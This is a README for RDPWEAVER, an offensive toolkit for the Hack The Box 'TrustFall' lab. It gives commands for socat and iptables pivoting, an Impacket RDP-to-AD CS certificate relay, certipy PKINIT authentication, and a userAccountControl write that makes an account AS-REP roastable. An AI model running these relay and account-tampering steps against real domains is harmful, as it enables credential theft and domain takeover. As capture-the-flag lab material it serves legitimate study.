# RDPWEAVER

![Category](https://img.shields.io/badge/CATEGORY-ACTIVE%20DIRECTORY-red?style=for-the-badge) ![Target](https://img.shields.io/badge/TARGET-RDP%20%2F%20ADCS-blue?style=for-the-badge) ![Python](https://img.shields.io/badge/PYTHON-3.9%2B-green?style=for-the-badge&logo=python&logoColor=white) ![Author](https://img.shields.io/badge/AUTHOR-PEDRO%20ARAIZ%20(ARAIZCORP)-1f2937?style=for-the-badge) [![Stars](https://img.shields.io/github/stars/araizcorp/RDPWEAVER?style=for-the-badge&color=gold)](https://github.com/araizcorp/RDPWEAVER/stargazers)


AraizCorp single-file tooling for the RDP/CredSSP to AD CS relay stage of
Hack The Box **TrustFall**. The project is deliberately separate from the CVE
repositories: it combines a lab-specific pivot helper, an Impacket relay
orchestrator and a reversible Active Directory UAC helper.

> Use only in systems you own or are explicitly authorised to test.

![RDPWEAVER startup](screenshots/01-rdpweaver-startup.png)

## Components

| File | Purpose |
|---|---|
| `ticketweaver.py` | Configures the WS02 address, removes conflicting DNAT rules, applies a scoped firewall rule and manages the `socat` forwarder on `ticket01`. |
| `rdpweaver.py` | Checks AD CS over HTTPS, starts Impacket's RDP relay, applies a runtime CSR compatibility fix for modern pyOpenSSL and stops after the first PFX. |
| `uac_write.py` | Reads, applies and restores the delegated `userAccountControl` change used in the `david.m` to `luis.mody` transition. |
| `viewer.py` | Serves the HTML writeup and screenshots locally from `127.0.0.1` using only Python's standard library. |
| `docs/HTB_TrustFall_Writeup.html` | Redacted English technical writeup with verified results and limitations. |
| `screenshots/` | Redacted execution and BloodHound evidence used by the writeup. |

## Requirements

```bash
sudo apt update
sudo apt install impacket-scripts certipy-ad libfaketime
```

`ticket01` requires Python 3, `ip`, `iptables` and `socat`.

## Pivot-side setup

```bash
sudo python3 ticketweaver.py setup --kali-ip ATTACKER_VPN_IP
sudo python3 ticketweaver.py status
```

Cleanup:

```bash
sudo python3 ticketweaver.py cleanup
```

## Relay-side usage

```bash
sudo python3 rdpweaver.py \
  --listen-ip ATTACKER_VPN_IP \
  --listen-port 3389 \
  --adcs-url 'https://dc01.trustfall.htb/certsrv/certfnsh.asp' \
  --template User \
  --domain trustfall.htb \
  --dc-ip 192.168.1.32 \
  --username david.m \
  --faketime '+7 hours' \
  --debug
```

![Certificate collected](screenshots/02-adcs-certificate-collected.png)

Measure the DC clock before authenticating; the offset belongs to the current
instance and must not be assumed:

```bash
date -u
curl -skI https://dc01.trustfall.htb/certsrv/ | grep -i '^date:'
```

On Kali the executable is named `certipy-ad`:

```bash
faketime '+7 hours' certipy-ad auth \
  -pfx rdpweaver-loot/DAVID.M.pfx \
  -username david.m \
  -domain trustfall.htb \
  -dc-ip 192.168.1.32 \
  -ns 192.168.1.32
```

## UAC helper

```bash
python3 uac_write.py status  --hash NT_HASH
python3 uac_write.py apply   --hash NT_HASH
python3 uac_write.py restore --hash NT_HASH
```

The helper reads the value back after every operation. `restore` disables the
target account and removes `DONT_REQ_PREAUTH`; run it only after dependent
steps are complete.

## Local writeup viewer

```bash
python3 viewer.py
```

The viewer opens `docs/HTB_TrustFall_Writeup.html` with its repository-relative
screenshots. It binds to `127.0.0.1:8088` by default; use `--no-browser` on a
headless system.

## Supported result and limitation

The lab run verified the chain through the AD CS relay, certificate issuance,
PKINIT, the delegated UAC write, AS-REP recovery, OU takeover, WinRM access,
WinSCP credential recovery and MinIO enumeration.

The collected BloodHound, LDAP, SYSVOL, WSUS and MinIO evidence did **not**
establish a non-administrative path from the compromised principals to
`PKI_Managers`. The final ESC7 demonstration in the referenced public research
used pre-existing Administrator material. The writeup preserves that boundary
instead of presenting the external credential as an exploit result.

## Repository hygiene

The `.gitignore` excludes PFX files, Kerberos caches, hashes, flags, loot and
private keys. Review screenshots and terminal output before every publication.

## Research credit

Topology and comparative research:
[HavocSec TrustFall writeup](https://havocsec.dev/pentesting/hackthebox/htb-trustfall-complete-writeup-osticket-mpdf-arbitrary-file-read-inetutils-telnetd-new-environ-auth-bypass-esc8-credssp-relay-writedacl-ou-takeover-and-esc7-subca-abuse-to-root#4).

RDPWEAVER is an independent wrapper and does not reproduce the article's
CC BY-NC-ND implementation of `ws02_rdp_capture.py`.

---

> ⭐ **If this tool helped you, please leave a Star on [RDPWEAVER](https://github.com/araizcorp/RDPWEAVER)!**
